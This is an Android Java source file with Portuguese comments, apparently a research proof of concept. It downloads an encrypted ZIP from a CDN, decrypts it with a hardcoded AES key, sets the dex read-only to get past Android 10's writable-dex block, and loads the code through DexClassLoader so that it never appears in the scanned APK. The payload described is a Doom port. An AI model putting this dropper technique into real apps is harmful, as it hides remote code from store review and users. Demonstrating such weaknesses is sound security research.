package com.poc.dynload;

import android.content.Context;
import android.os.Build;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.zip.ZipEntry;
import java.util.zip.ZipInputStream;

import javax.crypto.Cipher;
import javax.crypto.spec.IvParameterSpec;
import javax.crypto.spec.SecretKeySpec;

import dalvik.system.DexClassLoader;

/**
 * O coração da PoC (fase 2): pega um ZIP encriptado embutido em assets,
 * decripta, extrai e EXECUTA código que não estava no classes.dex do APK.
 *
 * payload.enc  --decrypt-->  payload.zip  contendo:
 *     glue.jar                     (classes do jogo, em dex)
 *     libdoomgeneric-arm64-v8a.so
 *     libdoomgeneric-armeabi-v7a.so
 *     libdoomgeneric-x86_64.so
 *
 * FASE 3 (esta): o payload NÃO está no APK. É baixado da CDN em runtime
 * (download(PAYLOAD_URL)) — a ÚNICA mudança em relação à fase 2, que lia o
 * mesmo payload.enc de assets. O ZIP/decripta/extrai/carga seguem idênticos.
 *
 * Chave/IV abaixo são só ofuscação de demo — não é segurança de verdade,
 * e esse é justamente o ponto: o APK passou limpo na assinatura.
 */
public final class PayloadLoader {

    // CDN (S3 privado + CloudFront). O arquivo é o mesmo payload.enc da fase 2.
    private static final String PAYLOAD_URL =
            "https://cdn.brunojet.com.br/doom/payload.enc";

    // AES-256-CBC, sem salt (combina com `openssl enc -nosalt -K .. -iv ..`)
    private static final byte[] KEY = hex(
            "000102030405060708090a0b0c0d0e0f101112131415161718191a1b1c1d1e1f");
    private static final byte[] IV = hex("0f0e0d0c0b0a09080706050403020100");

    private PayloadLoader() {}

    public static GamePayload load(Context ctx) throws Exception {
        File work = new File(ctx.getCodeCacheDir(), "payload");
        deleteDir(work);
        work.mkdirs();

        // 1) baixa da CDN e decripta (fase 2 fazia readAsset aqui)
        byte[] zip = decrypt(download(PAYLOAD_URL));

        // 2) extrai
        unzip(zip, work);

        // 3) escolhe a .so da ABI e deixa no dir com o nome libdoomgeneric.so
        String abi = Build.SUPPORTED_ABIS[0];
        File soSrc = new File(work, "libdoomgeneric-" + abi + ".so");
        if (!soSrc.exists()) {
            throw new IOException("Sem .so para a ABI " + abi
                    + " (SUPPORTED_ABIS=" + java.util.Arrays.toString(Build.SUPPORTED_ABIS) + ")");
        }
        File soDst = new File(work, "libdoomgeneric.so");
        soDst.delete();
        soSrc.renameTo(soDst);
        // De propósito NÃO carregamos a .so aqui. A lib e a classe DoomNative
        // precisam estar no MESMO classloader, senão os métodos nativos não
        // resolvem (UnsatisfiedLinkError). Então o dir vira librarySearchPath
        // do DexClassLoader e o próprio payload faz System.loadLibrary. Em
        // device endurecido (W^X) a carga pode ser barrada pelo SELinux — aí
        // o erro É o resultado da PoC.

        // 4) carrega o dex (glue.jar) e instancia a View por reflexão
        File jar = new File(work, "glue.jar");
        // Android 10+ recusa carregar um dex GRAVÁVEL (SecurityException:
        // "Writable dex file ... is not allowed"). "Bypass" documentado e
        // trivial: marcar como somente-leitura. A trava existe, mas não segura.
        jar.setReadOnly();
        DexClassLoader dcl = new DexClassLoader(
                jar.getAbsolutePath(),
                work.getAbsolutePath(),   // optimizedDir (ignorado em ART recente)
                work.getAbsolutePath(),   // librarySearchPath: acha libdoomgeneric.so
                ctx.getClassLoader());    // pai = app, pra achar android.* e GamePayload

        Class<?> cls = dcl.loadClass("com.poc.dynload.DoomView");
        Object instance = cls.getConstructor(Context.class).newInstance(ctx);
        return (GamePayload) instance;
    }

    // ---------------- helpers ----------------

    private static byte[] decrypt(byte[] in) throws Exception {
        Cipher c = Cipher.getInstance("AES/CBC/PKCS5Padding");
        c.init(Cipher.DECRYPT_MODE, new SecretKeySpec(KEY, "AES"), new IvParameterSpec(IV));
        return c.doFinal(in);
    }

    // Baixa o payload da CDN por HTTPS. É chamado FORA da UI thread
    // (MenuActivity faz o load num Thread) — senão: NetworkOnMainThreadException.
    private static byte[] download(String urlStr) throws IOException {
        HttpURLConnection conn = (HttpURLConnection) new URL(urlStr).openConnection();
        conn.setConnectTimeout(15000);
        conn.setReadTimeout(30000);
        conn.setInstanceFollowRedirects(true);
        conn.setRequestProperty("Accept", "application/octet-stream");
        try {
            int code = conn.getResponseCode();
            if (code != HttpURLConnection.HTTP_OK) {
                throw new IOException("CDN HTTP " + code + " em " + urlStr);
            }
            try (InputStream in = conn.getInputStream()) {
                return readAll(in);
            }
        } finally {
            conn.disconnect();
        }
    }

    private static void unzip(byte[] zipBytes, File dir) throws IOException {
        try (ZipInputStream zis = new ZipInputStream(new java.io.ByteArrayInputStream(zipBytes))) {
            ZipEntry e;
            byte[] buf = new byte[1 << 16];
            while ((e = zis.getNextEntry()) != null) {
                if (e.isDirectory()) continue;
                File out = new File(dir, new File(e.getName()).getName()); // achata caminho
                try (OutputStream os = new FileOutputStream(out)) {
                    int n;
                    while ((n = zis.read(buf)) > 0) os.write(buf, 0, n);
                }
            }
        }
    }

    private static byte[] readAll(InputStream in) throws IOException {
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        byte[] buf = new byte[1 << 16];
        int n;
        while ((n = in.read(buf)) > 0) bos.write(buf, 0, n);
        return bos.toByteArray();
    }

    private static void deleteDir(File d) {
        File[] fs = d.listFiles();
        if (fs != null) for (File f : fs) { if (f.isDirectory()) deleteDir(f); f.delete(); }
    }

    private static byte[] hex(String s) {
        int n = s.length() / 2;
        byte[] b = new byte[n];
        for (int i = 0; i < n; i++)
            b[i] = (byte) Integer.parseInt(s.substring(i * 2, i * 2 + 2), 16);
        return b;
    }
}
